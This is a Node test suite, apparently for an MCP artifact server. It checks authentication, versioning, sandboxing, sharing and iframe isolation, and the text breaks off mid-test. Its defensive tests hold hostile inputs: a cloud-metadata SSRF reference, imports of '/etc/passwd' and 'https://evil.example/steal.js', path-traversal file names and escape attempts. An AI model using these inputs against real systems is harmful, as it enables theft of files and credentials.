import { testLiveState } from "./live-state.mjs";
import { testWorkspaces } from "./template-workspaces.mjs";
import { reviewBrowser } from "./review-browser.mjs";
import test from "node:test";
import assert from "node:assert/strict";
import { mkdtemp, readFile, mkdir, rm, readdir } from "node:fs/promises";
import { existsSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { spawn } from "node:child_process";
import { createServer } from "node:net";
import { randomUUID, randomBytes } from "node:crypto";
import { setTimeout as delay } from "node:timers/promises";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { StreamableHTTPClientTransport } from "@modelcontextprotocol/sdk/client/streamableHttp.js";
import { StdioClientTransport } from "@modelcontextprotocol/sdk/client/stdio.js";
import { chromium, expect } from "@playwright/test";
import { DatabaseSync } from "node:sqlite";

test(
  "artifact server: protocol, persistence, browser, sharing and isolation",
  { timeout: 180000 },
  async (t) => {
    const dir = await mkdtemp(join(tmpdir(), "open-artifact-eval-"));
    const socket = createServer();
    await new Promise((r) => socket.listen(0, "127.0.0.1", r));
    const port = socket.address().port;
    await new Promise((r) => socket.close(r));
    const origin = `http://127.0.0.1:${port}`,
      token = randomBytes(32).toString("hex"),
      password = randomBytes(20).toString("hex");
    let server,
      browser,
      client,
      logs = "";
    const env = {
      ...process.env,
      PORT: String(port),
      HOST: "127.0.0.1",
      PUBLIC_URL: origin,
      DATA_DIR: dir,
      ARTIFACT_USERNAME: "Owner",
      ARTIFACT_PASSWORD: password,
      ARTIFACT_API_TOKEN: token,
      RUST_LOG: "warn",
    };
    async function boot() {
      server = spawn(resolve("target/debug/open-artifact"), [], {
        env,
        stdio: ["ignore", "pipe", "pipe"],
      });
      server.stdout.on("data", (d) => (logs += d));
      server.stderr.on("data", (d) => (logs += d));
      for (let i = 0; i < 100; i++) {
        if (server.exitCode !== null) throw new Error(`Server exited: ${logs}`);
        try {
          if ((await fetch(`${origin}/healthz`)).ok) return;
        } catch {}
        await delay(100);
      }
      throw new Error(`Server failed to start: ${logs}`);
    }
    async function stop() {
      if (server && server.exitCode === null) {
        const exited = new Promise((r) => server.once("exit", r));
        server.kill("SIGTERM");
        await exited;
      }
    }
    t.after(async () => {
      await client?.close();
      await browser?.close();
      await stop();
      await rm(dir, { recursive: true, force: true });
    });
    async function request(
      path,
      { body, auth = true, cookie, headers = {}, method } = {},
    ) {
      return fetch(`${origin}${path}`, {
        method: method || (body ? "POST" : "GET"),
        headers: {
          ...(auth ? { Authorization: `Bearer ${token}` } : {}),
          ...(body ? { "Content-Type": "application/json" } : {}),
          ...(cookie ? { Cookie: cookie, Origin: origin } : {}),
          ...(cookie?.startsWith("oa_link_")
            ? { "X-Artifact-Link": cookie.slice(8, cookie.indexOf("=")) }
            : {}),
          ...headers,
        },
        body: body ? JSON.stringify(body) : undefined,
      });
    }
    async function call(name, args = {}) {
      const r = await client.callTool({ name, arguments: args });
      assert.equal(r.isError, false, JSON.stringify(r));
      return r.structuredContent || JSON.parse(r.content[0].text);
    }
    async function get(id) {
      return call("get_artifact", { artifact_id: id });
    }
    async function act(id, name, input = {}, options = {}) {
      const current = await get(id);
      return request(`/api/artifacts/${id}/actions`, {
        body: {
          action: name,
          input,
          expected_version: current.version,
          expected_revision: current.revision,
          request_id: randomUUID(),
          ...options,
        },
      });
    }
    await boot();
    client = new Client({ name: "open-artifact-evals", version: "1.0.0" });
    await client.connect(
      new StreamableHTTPClientTransport(new URL(`${origin}/mcp`), {
        requestInit: { headers: { Authorization: `Bearer ${token}` } },
      }),
    );
    let first,
      second,
      share,
      shareCookie,
      assetId,
      videoId,
      ownerCookie,
      receiptPayload,
      workbench;
    await t.test(
      "official MCP client discovers tools, embedded skill, resources and prompt",
      async () => {
        const tools = await client.listTools();
        assert.ok(
          tools.tools.some((tool) => tool.name === "open_artifact_test"),
        );
        const resources = await client.listResources();
        assert.equal(resources.resources.length, 3);
        const skill = await client.readResource({
          uri: "artifact://skill/build-artifact",
        });
        assert.match(skill.contents[0].text, /useQueryParam/);
        const bundled = await call("get_building_skill");
        assert.equal(
          bundled.skill,
          await readFile("skills/build-artifact/SKILL.md", "utf8"),
        );
        const prompts = await client.listPrompts();
        assert.equal(prompts.prompts[0].name, "build-artifact");
        const prompt = await client.getPrompt({
          name: "build-artifact",
          arguments: { request: "Build a shared counter" },
        });
        assert.match(prompt.messages[0].content.text, /Build a shared counter/);
      },
    );
    await t.test(
      "the shipped skill example creates a working versioned artifact",
      async () => {
        const doc = await readFile(
          "skills/build-artifact/references/example.md",
          "utf8",
        );
        const source = doc.match(/```jsx\n([\s\S]*?)```/)[1];
        const actions = JSON.parse(doc.match(/```json\n([\s\S]*?)```/)[1]);
        first = await call("create_artifact", {
          title: "Shared counter",
          source,
          initial_state: { count: 0, lastEditedBy: null },
          actions,
        });
        assert.match(first.artifact_id, /^[0-9a-f-]{36}$/);
        assert.equal(first.version, 1);
        assert.equal(first.url, `${origin}/a/${first.artifact_id}`);
        second = await call("create_artifact", {
          title: "Private second artifact",
          source:
            "export default function App(){return <h1>Separate space</h1>}",
          initial_state: { secret: "separate" },
        });
        const list = await call("list_artifacts");
        assert.equal(list.artifacts.length, 2);
        assert.ok(
          existsSync(
            join(dir, "artifacts", first.artifact_id, "artifact.sqlite"),
          ),
        );
        assert.ok(
          existsSync(
            join(dir, "artifacts", second.artifact_id, "artifact.sqlite"),
          ),
        );
        assert.deepEqual((await get(first.artifact_id)).state, {
          count: 0,
          lastEditedBy: null,
        });
      },
    );
    await t.test(
      "authentication, origin checks, sessions and protocol errors",
      async () => {
        assert.equal(
          (await request("/api/artifacts", { auth: false })).status,
          401,
        );
        assert.equal(
          (
            await request("/mcp", {
              auth: false,
              body: { jsonrpc: "2.0", id: 1, method: "tools/list" },
            })
          ).status,
          401,
        );
        assert.equal(
          (
            await request("/api/artifacts", {
              headers: { Origin: "https://evil.example" },
            })
          ).status,
          403,
        );
        assert.equal(
          (
            await request("/mcp", {
              headers: { Origin: "null" },
              body: { jsonrpc: "2.0", id: 1, method: "tools/list" },
            })
          ).status,
          403,
        );
        assert.equal(
          (
            await request("/api/login", {
              auth: false,
              body: { username: "Owner", password: "wrong" },
            })
          ).status,
          401,
        );
        const login = await request("/api/login", {
          auth: false,
          body: { username: "Owner", password },
        });
        assert.equal(login.status, 200);
        assert.match(
          login.headers.get("set-cookie"),
          /HttpOnly; SameSite=Strict/,
        );
        ownerCookie = login.headers.get("set-cookie").split(";")[0];
        assert.equal(
          (await request("/api/me", { auth: false, cookie: ownerCookie }))
            .status,
          200,
        );
        assert.equal(
          (
            await request("/api/logout", {
              auth: false,
              headers: { Cookie: ownerCookie },
              body: {},
            })
          ).status,
          403,
        );
        const bad = await request("/mcp", {
          body: { jsonrpc: "2.0", id: 2, method: "unknown" },
        });
        assert.equal((await bad.json()).error.code, -32601);
        const missing = await request("/mcp", {
          body: {
            jsonrpc: "2.0",
            id: 3,
            method: "tools/call",
            params: { name: "create_artifact", arguments: {} },
          },
        });
        assert.equal((await missing.json()).error.code, -32602);
        assert.equal(
          (
            await request("/mcp", {
              body: { jsonrpc: "2.0", method: "notifications/initialized" },
            })
          ).status,
          202,
        );
        assert.equal(
          (
            await request("/mcp", {
              body: { jsonrpc: "2.0", id: 1, method: "ping" },
              headers: { "MCP-Protocol-Version": "1900-01-01" },
            })
          ).status,
          400,
        );
        assert.equal((await request("/mcp")).status, 405);
      },
    );
    await t.test(
      "updates preserve state; historical code and optimistic conflicts",
      async () => {
        const id = first.artifact_id;
        assert.equal((await act(id, "increment", { by: 2 })).status, 200);
        const u = await call("update_artifact", {
          artifact_id: id,
          expected_version: 1,
          title: "Team counter",
        });
        assert.equal(u.version, 2);
        const old = await call("get_artifact", { artifact_id: id, version: 1 });
        assert.equal(old.spec.title, "Shared counter");
        assert.equal(old.state.count, 2);
        assert.equal(old.current_version, 2);
        const current = await get(id);
        assert.equal(current.spec.title, "Team counter");
        assert.equal(current.state.lastEditedBy, "Owner");
        const conflict = await request("/api/tools/update_artifact", {
          body: { artifact_id: id, expected_version: 1, title: "Lost edit" },
        });
        assert.equal(conflict.status, 409);
        const invalid = await request("/api/tools/update_artifact", {
          body: {
            artifact_id: id,
            expected_version: 2,
            source: "export default function {",
          },
        });
        assert.equal(invalid.status, 400);
        assert.equal((await get(id)).version, 2);
      },
    );
    await t.test(
      "registered actions validate input, roll back failures, and bound execution",
      async () => {
        const id = first.artifact_id;
        assert.equal((await act(id, "increment", { by: -1 })).status, 400);
        assert.equal(
          (await act(id, "increment", { by: 1, actor: { name: "Forged" } }))
            .status,
          400,
        );
        const badSources = {
          fail: "state.count=999; throw new Error('rollback');",
          loop: "while(true) {}",
          memory: "return {x:'x'.repeat(30_000_000)};",
          io: "state.count=999; return process.env;",
        };
        for (const [name, source] of Object.entries(badSources)) {
          const state = await get(id);
          await call("register_action", {
            artifact_id: id,
            expected_version: state.version,
            name,
            source,
            input_schema: { type: "object" },
          });
          const before = await get(id);
          const response = await act(id, name);
          assert.equal(response.status, 400, name);
          const after = await get(id);
          assert.deepEqual(after.state, before.state);
          assert.equal(after.revision, before.revision);
        }
        const state = await get(id);
        const external = await request("/api/tools/register_action", {
          body: {
            artifact_id: id,
            expected_version: state.version,
            name: "ssrf",
            source: "return state;",
            input_schema: { $ref: "http://169.254.169.254/latest/meta-data/" },
          },
        });
        assert.equal(external.status, 400);
        assert.deepEqual((await get(second.artifact_id)).state, {
          secret: "separate",
        });
      },
    );
    await t.test(
      "parallel actions cannot lose updates and retried requests execute once",
      async () => {
        const id = first.artifact_id;
        const state = await get(id);
        const payload = {
          action: "increment",
          input: { by: 1 },
          expected_version: state.version,
          expected_revision: state.revision,
        };
        const responses = await Promise.all(
          Array.from({ length: 6 }, () =>
            request(`/api/artifacts/${id}/actions`, {
              body: { ...payload, request_id: randomUUID() },
            }),
          ),
        );
        assert.equal(responses.filter((r) => r.status === 200).length, 1);
        assert.equal(responses.filter((r) => r.status === 409).length, 5);
        const latest = await get(id);
        assert.equal(latest.state.count, state.state.count + 1);
        receiptPayload = {
          ...payload,
          expected_revision: latest.revision,
          request_id: randomUUID(),
        };
        const a = await request(`/api/artifacts/${id}/actions`, {
          body: receiptPayload,
        });
        assert.equal(a.status, 200);
        const receipt = await a.json();
        const b = await request(`/api/artifacts/${id}/actions`, {
          body: receiptPayload,
        });
        assert.deepEqual(await b.json(), receipt);
        assert.equal(
          (
            await request(`/api/artifacts/${id}/actions`, {
              body: { ...receiptPayload, input: { by: 2 } },
            })
          ).status,
          400,
        );
      },
    );
    await t.test(
      "private assets are versioned; compiler rejects filesystem and network imports",
      async () => {
        const id = first.artifact_id;
        let current = await get(id);
        const asset = await call("upload_asset", {
          artifact_id: id,
          expected_version: current.version,
          name: "pixel.png",
          mime: "image/png",
          data_base64:
            "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+jRZkAAAAASUVORK5CYII=",
        });
        assetId = asset.asset.id;
        const res = await request(`/api/artifacts/${id}/assets/${assetId}`);
        assert.equal(res.status, 200);
        assert.equal(res.headers.get("content-type"), "image/png");
        assert.ok((await res.arrayBuffer()).byteLength > 0);
        assert.equal(
          (
            await request(`/api/artifacts/${id}/assets/${assetId}`, {
              auth: false,
            })
          ).status,
          401,
        );
        assert.equal(
          (
            await request(
              `/api/artifacts/${second.artifact_id}/assets/${assetId}`,
            )
          ).status,
          404,
        );
        const video = await call("upload_asset", {
          artifact_id: id,
          expected_version: asset.version,
          name: "clip.webm",
          mime: "video/webm",
          data_base64: (await readFile("evals/fixtures/clip.webm")).toString(
            "base64",
          ),
        });
        videoId = video.asset.id;
        current = await get(id);
        for (const name of [
          "../escape.png",
          "/tmp/escape.png",
          "..\\escape.png",
        ])
          assert.equal(
            (
              await request("/api/tools/upload_asset", {
                body: {
                  artifact_id: id,
                  expected_version: current.version,
                  name,
                  mime: "image/png",
                  data_base64: "YQ==",
                },
              })
            ).status,
            400,
          );
        for (const specifier of [
          "node:fs",
          "/etc/passwd",
          "../src/main.rs",
          "https://evil.example/steal.js",
        ]) {
          const result = await request("/api/tools/update_artifact", {
            body: {
              artifact_id: id,
              expected_version: current.version,
              source: `import stolen from ${JSON.stringify(specifier)}; export default function App(){return <div>{stolen}</div>}`,
            },
          });
          assert.equal(result.status, 400, specifier);
        }
        const dynamic = await request("/api/tools/update_artifact", {
          body: {
            artifact_id: id,
            expected_version: current.version,
            source:
              'const path="/etc/passwd"; import(path); export default function App(){return <div/>}',
          },
        });
        assert.equal(dynamic.status, 400);
        const original = await call("get_artifact", {
          artifact_id: id,
          version: 2,
        });
        const source = `
          import { useAsset } from '@artifact/sdk';
          import Counter from '@/components/Counter';
          export default function App() {
            const image = useAsset('${assetId}');
            const video = useAsset('${videoId}');
            return <>
              <Counter />
              {image && <img src={image} alt="Uploaded pixel" />}
              {video && <video src={video} width={16} height={16} muted controls aria-label="Uploaded clip" />}
            </>;
          }`;
        await call("update_artifact", {
          artifact_id: id,
          expected_version: current.version,
          source,
          components: { "components/Counter.jsx": original.spec.source },
        });
        assert.ok(
          (await readdir(join(dir, "artifacts", id, "assets"))).every((name) =>
            /^[a-f0-9-]{36}$/.test(name),
          ),
        );
      },
    );
    await t.test(
      "the full shadcn catalog bundles with pinned dependencies",
      async () => {
        const catalog = await call("list_components");
        assert.equal(catalog.files.length, 58);
        const imports = catalog.files
          .map(
            (path, i) =>
              `import * as C${i} from ${JSON.stringify("@/" + path)};`,
          )
          .join("\n");
        const source =
          imports +
          `\nconst modules=[${catalog.files.map((_, i) => `C${i}`).join(",")}]; export default function App(){return <h1>{modules.map(m=>Object.keys(m).length).join(',')}</h1>}`;
        await call("create_artifact", {
          title: "Catalog build eval",
          source,
          initial_state: {},
        });
        workbench = await call("create_artifact", {
          title: "Component workbench",
          source: await readFile("evals/fixtures/ui-showcase.tsx", "utf8"),
          initial_state: { note: "" },
          actions: {
            save: {
              source: "state.note=input.note; return state;",
              input_schema: {
                type: "object",
                properties: { note: { type: "string", maxLength: 200 } },
                required: ["note"],
                additionalProperties: false,
              },
            },
          },
        });
      },
    );
    await t.test(
      "patching an intentionally empty component catalog preserves deletions",
      async () => {
        const { artifact_id } = await call("create_artifact", {
          title: "Empty catalog",
          source: "export default () => null",
        });
        const { files } = await call("list_components", { artifact_id });
        await call("update_components", {
          artifact_id,
          expected_version: 1,
          components: Object.fromEntries(files.map((path) => [path, null])),
        });
        await call("update_components", {
          artifact_id,
          expected_version: 2,
          components: { "lib/only.ts": "export const only = true;" },
        });
        assert.deepEqual(
          (await call("list_components", { artifact_id })).files,
          ["lib/only.ts"],
        );
      },
    );
    await t.test(
      "component edits are isolated, immutable and atomic, with a closed import boundary",
      async () => {
        const path = "components/ui/button.tsx";
        const original = await call("get_component", {
          artifact_id: workbench.artifact_id,
          path,
        });
        const source = original.source
          .replace(
            'data-slot="button"',
            'data-slot="button" data-artifact-custom="yes"',
          )
          .replace("rounded-md", "rounded-full");
        const result = await call("update_components", {
          artifact_id: workbench.artifact_id,
          expected_version: 1,
          components: { [path]: source },
          css: ":root { --primary: #17613c; --primary-foreground: #fff; }",
        });
        assert.equal(result.version, 2);
        assert.equal(
          (
            await call("get_component", {
              artifact_id: workbench.artifact_id,
              path,
            })
          ).source,
          source,
        );
        assert.equal(
          (
            await call("get_component", {
              artifact_id: workbench.artifact_id,
              path,
              version: 1,
            })
          ).source,
          original.source,
        );
        assert.equal(
          (
            await call("get_component", {
              artifact_id: second.artifact_id,
              path,
            })
          ).source,
          original.source,
        );
        assert.equal(
          (await call("get_component", { path })).source,
          original.source,
        );
        for (const components of [
          { "../../other.tsx": "export default 1" },
          {
            "components/Bad.tsx":
              "import secret from '/etc/passwd'; export default secret",
          },
          {
            "components/Bad.tsx":
              "import secret from '@/../../../etc/passwd'; export default secret",
          },
          {
            "components/Bad.tsx":
              "import secret from 'react/../../package.json'; export default secret",
          },
          {
            "components/Bad.tsx":
              "const path='/etc/passwd'; import(path); export default 1",
          },
          { "components/ui/button.tsx": null },
        ]) {
          const response = await request("/api/tools/update_components", {
            body: {
              artifact_id: workbench.artifact_id,
              expected_version: 2,
              components,
              css: ":root {--primary:red} ",
            },
          });
          assert.equal(response.status, 400, JSON.stringify(components));
        }
        assert.equal((await get(workbench.artifact_id)).version, 2);
        assert.deepEqual((await get(workbench.artifact_id)).state, {
          note: "",
        });
        const stale = await request("/api/tools/update_components", {
          body: {
            artifact_id: workbench.artifact_id,
            expected_version: 1,
            components: { [path]: original.source },
          },
        });
        assert.equal(stale.status, 409);
      },
    );
    await t.test(
      "shares require unique codes, bind identity, and cannot access other artifacts",
      async () => {
        share = await call("create_share", {
          artifact_id: first.artifact_id,
          name: "Ada",
          can_edit: true,
        });
        const other = await call("create_share", {
          artifact_id: first.artifact_id,
          name: "Grace",
          can_edit: false,
        });
        assert.notEqual(share.code, other.code);
        assert.equal(
          (
            await request(`/api/shares/${share.share_id}/redeem`, {
              auth: false,
              body: { code: "wrong" },
            })
          ).status,
          401,
        );
        assert.equal(
          (
            await request(`/api/shares/${share.share_id}/redeem`, {
              auth: false,
              body: { code: other.code },
            })
          ).status,
          401,
        );
        const redeem = await request(`/api/shares/${share.share_id}/redeem`, {
          auth: false,
          body: { code: share.code },
        });
        assert.equal(redeem.status, 200);
        shareCookie = redeem.headers.get("set-cookie").split(";")[0];
        const view = await request(`/api/artifacts/${first.artifact_id}`, {
          auth: false,
          cookie: shareCookie,
        });
        const data = await view.json();
        assert.equal(data.actor.name, "Ada");
        assert.equal(data.actor.role, "editor");
        assert.equal(data.spec.actions, undefined);
        assert.equal(data.spec.source, undefined);
        assert.equal(
          (
            await request(`/api/artifacts/${second.artifact_id}`, {
              auth: false,
              cookie: shareCookie,
            })
          ).status,
          401,
        );
        assert.equal(
          (
            await request("/api/artifacts", {
              auth: false,
              cookie: shareCookie,
            })
          ).status,
          401,
        );
        assert.equal(
          (
            await request("/api/tools/list_artifacts", {
              auth: false,
              cookie: shareCookie,
              body: {},
            })
          ).status,
          401,
        );
        assert.equal(
          (
            await request(`/api/artifacts/${first.artifact_id}/actions`, {
              auth: false,
              cookie: shareCookie,
              body: {
                action: "increment",
                input: { by: 1 },
                expected_version: data.version,
                expected_revision: data.revision,
                request_id: randomUUID(),
              },
            })
          ).status,
          200,
        );
        assert.equal((await get(first.artifact_id)).state.lastEditedBy, "Ada");
        const readOnly = await request(`/api/shares/${other.share_id}/redeem`, {
          auth: false,
          body: { code: other.code },
        });
        const cookie = readOnly.headers.get("set-cookie").split(";")[0];
        const s = await get(first.artifact_id);
        assert.equal(
          (
            await request(`/api/artifacts/${first.artifact_id}/actions`, {
              auth: false,
              cookie,
              body: {
                action: "increment",
                input: { by: 1 },
                expected_version: s.version,
                expected_revision: s.revision,
                request_id: randomUUID(),
              },
            })
          ).status,
          403,
        );
        assert.equal(
          (
            await request(
              `/api/artifacts/${first.artifact_id}/assets/${assetId}`,
              { auth: false, cookie: shareCookie },
            )
          ).status,
          200,
        );
      },
    );
    await t.test(
      "real browser: React, assets, actions, reload, routing, sharing and iframe boundary",
      async () => {
        browser = await chromium.launch({
          headless: true,
          ...(existsSync("/usr/bin/chromium")
            ? { executablePath: "/usr/bin/chromium" }
            : {}),
          args: ["--no-sandbox"],
        });
        const baseline = await get(first.artifact_id);
        const preview = await call("open_artifact_test", {
          artifact_id: first.artifact_id,
        });
        assert.equal(preview.version, baseline.version);
        const previewPage = await browser.newPage({
          viewport: { width: 390, height: 844 },
        });
        await previewPage.goto(preview.url);
        const ui = previewPage.frameLocator(preview.frame_selector);
        await expect(ui.getByRole("button", { name: "Add one" })).toBeVisible();
        assert.match(await ui.locator("body").ariaSnapshot(), /Add one/);
        await expect
          .poll(() =>
            ui
              .getByAltText("Uploaded pixel")
              .evaluate((img) => img.naturalWidth),
          )
          .toBe(1);
        assert.ok((await previewPage.screenshot()).length > 1000);
        await ui.getByRole("button", { name: "Add one" }).click();
        await expect(ui.getByLabel("Count", { exact: true })).toHaveText(
          String(baseline.state.count + 1),
        );
        await previewPage.reload();
        await expect(ui.getByLabel("Count", { exact: true })).toHaveText(
          String(baseline.state.count + 1),
        );
        await ui.getByRole("tab", { name: "Activity", exact: true }).click();
        await previewPage.reload();
        await expect(ui.getByText("Last updated by Owner.")).toBeVisible();
        assert.equal(
          (await get(first.artifact_id)).revision,
          baseline.revision,
        );
        const testHeaders = {
          "X-Artifact-Test": new URL(preview.url).hash.slice(1),
        };
        assert.equal(
          (
            await request("/api/artifacts/" + second.artifact_id, {
              auth: false,
              headers: testHeaders,
            })
          ).status,
          401,
        );
        assert.equal(
          (
            await request("/api/artifacts", {
              auth: false,
              headers: testHeaders,
            })
          ).status,
          401,
        );
        await call("close_artifact_test", { session_id: preview.session_id });
        await previewPage.reload();
        await expect(
          previewPage.getByText(/test session has expired/),
        ).toBeVisible();
        await previewPage.close();
        const context = await browser.newContext();
        const page = await context.newPage();
        const errors = [];
        page.on("pageerror", (e) => errors.push(e.message));
        await page.goto(origin);
        await page.getByLabel("Username").fill("Owner");
        await page.getByLabel("Password", { exact: true }).fill(password);
        await page.getByRole("button", { name: "Sign in" }).click();
        await expect(
          page.getByRole("heading", { name: "Artifacts", exact: true }),
        ).toBeVisible();
        await mkdir("evals/results", { recursive: true });
        await page.screenshot({
          path: "evals/results/library.png",
          fullPage: true,
        });
        await page
          .getByRole("heading", { name: "Team counter", exact: true })
          .click();
        const frame = page.frameLocator("iframe");
        await expect(
          frame.getByRole("heading", { name: "Current count" }),
        ).toBeVisible();
        await expect(frame.getByAltText("Uploaded pixel")).toBeVisible();
        assert.equal(
          await frame
            .getByAltText("Uploaded pixel")
            .evaluate((img) => img.naturalWidth),
          1,
        );
        const clip = frame.getByLabel("Uploaded clip");
        await expect(clip).toBeVisible();
        await expect
          .poll(() => clip.evaluate((v) => v.readyState))
          .toBeGreaterThanOrEqual(2);
        assert.equal(await clip.evaluate((v) => v.videoWidth), 16);
        await clip.evaluate((v) => v.play());
        await expect
          .poll(() => clip.evaluate((v) => v.currentTime))
          .toBeGreaterThan(0.1);
        await clip.evaluate((v) => {
          v.pause();
          v.currentTime = 0.6;
        });
        await expect
          .poll(() => clip.evaluate((v) => v.currentTime))
          .toBeCloseTo(0.6, 1);
        const before = (await get(first.artifact_id)).state.count;
        await frame.getByRole("button", { name: "Add one" }).click();
        await expect(frame.getByLabel("Count", { exact: true })).toHaveText(
          String(before + 1),
        );
        await page.reload();
        await expect(frame.getByLabel("Count", { exact: true })).toHaveText(
          String(before + 1),
        );
        await frame.getByRole("tab", { name: "Activity", exact: true }).click();
        await expect(page).toHaveURL(/\?tab=activity$/);
        await expect(frame.getByText("Last updated by Owner.")).toBeVisible();
        await page.reload();
        await expect(frame.getByText("Last updated by Owner.")).toBeVisible();
        await frame.getByRole("tab", { name: "Counter", exact: true }).click();
        await expect(page).toHaveURL(/\?tab=counter$/);
        await page.goBack();
        await expect(frame.getByText("Last updated by Owner.")).toBeVisible();
        const child = page.frames().find((f) => f.url().endsWith("/frame"));
        await child.addStyleTag({
          content: ".viewer-bar { display: none !important }",
        });
        await expect(page.locator(".viewer-bar")).toBeVisible();
        await expect(page.locator(".viewer footer")).toHaveCount(0);
        const boundary = await child.evaluate(async () => {
          let dom = false,
            storage = false,
            network = false;
          try {
            void parent.document.body;
          } catch {
            dom = true;
          }
          try {
            localStorage.setItem("test", "x");
          } catch {
            storage = true;
          }
          try {
            await fetch("/api/artifacts");
          } catch {
            network = true;
          }
          const cookiesBlocked = (() => {
            try {
              void document.cookie;
              return false;
            } catch (error) {
              return error.name === "SecurityError";
            }
          })();
          return { dom, storage, network, cookiesBlocked };
        });
        assert.deepEqual(boundary, {
          dom: true,
          storage: true,
          network: true,
          cookiesBlocked: true,
        });
        const rtc = await child.evaluate(() =>
          [
            "RTCPeerConnection",
            "webkitRTCPeerConnection",
            "mozRTCPeerConnection",
            "RTCIceTransport",
          ].map((name) => ({
            name,
            disabled: globalThis[name] === undefined,
            locked:
              Object.getOwnPropertyDescriptor(globalThis, name).configurable ===
              false,
            replace: Reflect.defineProperty(globalThis, name, {
              value: function () {},
            }),
          })),
        );
        assert.ok(rtc.every((r) => r.disabled && r.locked && !r.replace));
        const frameResponse = await request("/frame", { auth: false });
        assert.match(
          frameResponse.headers.get("content-security-policy"),
          /webrtc 'block'/,
        );
        const bridge = await child.evaluate(
          () =>
            new Promise((resolve) => {
              const timer = setTimeout(() => resolve("timeout"), 3000);
              const handler = (event) => {
                if (event.data?.id === 9999) {
                  clearTimeout(timer);
                  removeEventListener("message", handler);
                  resolve(event.data.error);
                }
              };
              addEventListener("message", handler);
              parent.postMessage(
                {
                  channel: "artifact",
                  id: 9999,
                  method: "asset",
                  params: { id: "../../catalog.sqlite" },
                },
                "*",
              );
            }),
        );
        assert.match(bridge, /not available/);
        await page.getByRole("button", { name: "Share", exact: true }).click();
        await page
          .getByRole("menuitem", { name: "Share Link", exact: true })
          .click();
        await expect(page.getByRole("dialog")).toBeVisible();
        await page.getByRole("button", { name: /^Specific person/ }).click();
        await page.getByLabel("Name", { exact: true }).fill("Browser Guest");
        await page
          .getByRole("button", { name: "Create a private link", exact: true })
          .click();
        await expect(
          page.getByText("For Browser Guest", { exact: true }),
        ).toBeVisible();
        await page.getByLabel("Close sharing").click();
        await page.getByRole("button", { name: /^Artifact menu:/ }).click();
        await page.getByRole("menuitem", { name: "Version history" }).click();
        await page
          .getByRole("menuitemradio", { name: "Preview v1", exact: true })
          .click();
        await frame.getByRole("tab", { name: "Counter", exact: true }).click();
        await expect(
          frame.getByRole("button", { name: "Add one" }),
        ).toBeDisabled();
        await page.getByRole("button", { name: /^Artifact menu:/ }).click();
        await page.getByRole("menuitem", { name: "Version history" }).click();
        await page.getByRole("menuitemradio", { name: /Live ·/ }).click();
        await frame.getByRole("tab", { name: "Counter", exact: true }).click();
        await page.screenshot({
          path: "evals/results/artifact.png",
          fullPage: true,
        });
        await page.setViewportSize({ width: 390, height: 844 });
        await page.screenshot({
          path: "evals/results/mobile.png",
          fullPage: true,
        });
        assert.equal(
          await page.evaluate(
            () => document.documentElement.scrollWidth <= innerWidth,
          ),
          true,
        );
        const guest = await browser.newContext();
        const guestPage = await guest.newPage();
        await guestPage.goto(share.url);
        await guestPage
          .getByLabel("Access code", { exact: true })
          .fill(share.code);
        await guestPage.getByRole("button", { name: "Open artifact" }).click();
        const guestFrame = guestPage.frameLocator("iframe");
        await expect(guestFrame.getByText("Signed in as Ada.")).toBeVisible();
        await guestFrame.getByRole("button", { name: "Add one" }).click();
        await expect(
          guestFrame.getByLabel("Count", { exact: true }),
        ).toHaveText(String(before + 2));
        await expect(frame.getByLabel("Count", { exact: true })).toHaveText(
          String(before + 2),
          {
            timeout: 10000,
          },
        );
        await guestPage.reload();
        await expect(
          guestFrame.getByLabel("Count", { exact: true }),
        ).toHaveText(String(before + 2));
        assert.equal((await get(first.artifact_id)).state.lastEditedBy, "Ada");
        assert.deepEqual(errors, []);
        await context.close();
        await guest.close();
      },
    );
    await t.test(
      "MCP project reference, named states, browser assertions and design comparison",
      () => reviewBrowser({ browser, call, client }),
    );
    await t.test(
      "shadcn browser controls, keyboard access, themes, responsive layouts and truthful offline status",
      async () => {
        const context = await browser.newContext();
        const page = await context.newPage();
        const errors = [];
        page.on("pageerror", (e) => errors.push(e.message));
        await context.addCookies([
          {
            name: "oa_owner",
            value: ownerCookie.split("=")[1],
            url: origin,
            httpOnly: true,
            sameSite: "Strict",
          },
        ]);
        await page.goto(`${origin}/a/${workbench.artifact_id}`);
        const frame = page.frameLocator("iframe");
        await expect(
          frame.getByRole("heading", { name: "Release checklist" }),
        ).toBeVisible();
        const save = frame.getByRole("button", { name: "Save note" });
        await expect(save).toHaveAttribute("data-artifact-custom", "yes");
        assert.equal(
          await save.evaluate((el) => getComputedStyle(el).backgroundColor),
          "rgb(23, 97, 60)",
        );
        assert.ok(
          parseFloat(
            await save.evaluate((el) => getComputedStyle(el).borderRadius),
          ) > 100,
        );
        await frame
          .getByLabel("Shared note", { exact: true })
          .fill("Reviewed by the team");
        await save.click();
        await expect(
          frame.getByText("Saved note: Reviewed by the team"),
        ).toBeVisible();
        await frame
          .getByLabel("Review the release notes", { exact: true })
          .check();
        await frame.getByLabel("Priority", { exact: true }).click();
        await frame.getByRole("option", { name: "High", exact: true }).click();
        await expect(frame.getByLabel("Priority", { exact: true })).toHaveText(
          "High",
        );
        await frame.getByRole("button", { name: "Review settings" }).click();
        await expect(frame.getByRole("dialog")).toBeVisible();
        await page.keyboard.press("Escape");
        await expect(frame.getByRole("dialog")).toHaveCount(0);
        await expect(
          frame.getByRole("button", { name: "Review settings" }),
        ).toBeFocused();
        await frame.getByRole("tab", { name: "Schedule" }).click();
        await expect(page).toHaveURL(/tab=schedule/);
        await expect(frame.getByRole("grid")).toBeVisible();
        await frame.getByRole("tab", { name: "Checklist" }).click();
        await frame.getByLabel("Toggle sidebar").click();
        await page.getByRole("button", { name: "Share", exact: true }).click();
        await page
          .getByRole("menuitem", { name: "Share Link", exact: true })
          .click();
        await expect(page.getByRole("dialog")).toBeVisible();
        await page.keyboard.press("Escape");
        await expect(page.getByRole("dialog")).toHaveCount(0);
        await expect(
          page.getByRole("button", { name: "Share", exact: true }),
        ).toBeFocused();
        for (const width of [375, 768, 1280, 1920]) {
          await page.setViewportSize({ width, height: 900 });
          await expect(
            frame.getByRole("heading", { name: "Release checklist" }),
          ).toBeVisible();
          await frame.locator("body").evaluate(() => window.scrollTo(0, 0));
          await expect(
            frame.getByText("Note saved", { exact: true }),
          ).toHaveCount(0);
          assert.equal(
            await page.evaluate(
              () => document.documentElement.scrollWidth <= innerWidth,
            ),
            true,
          );
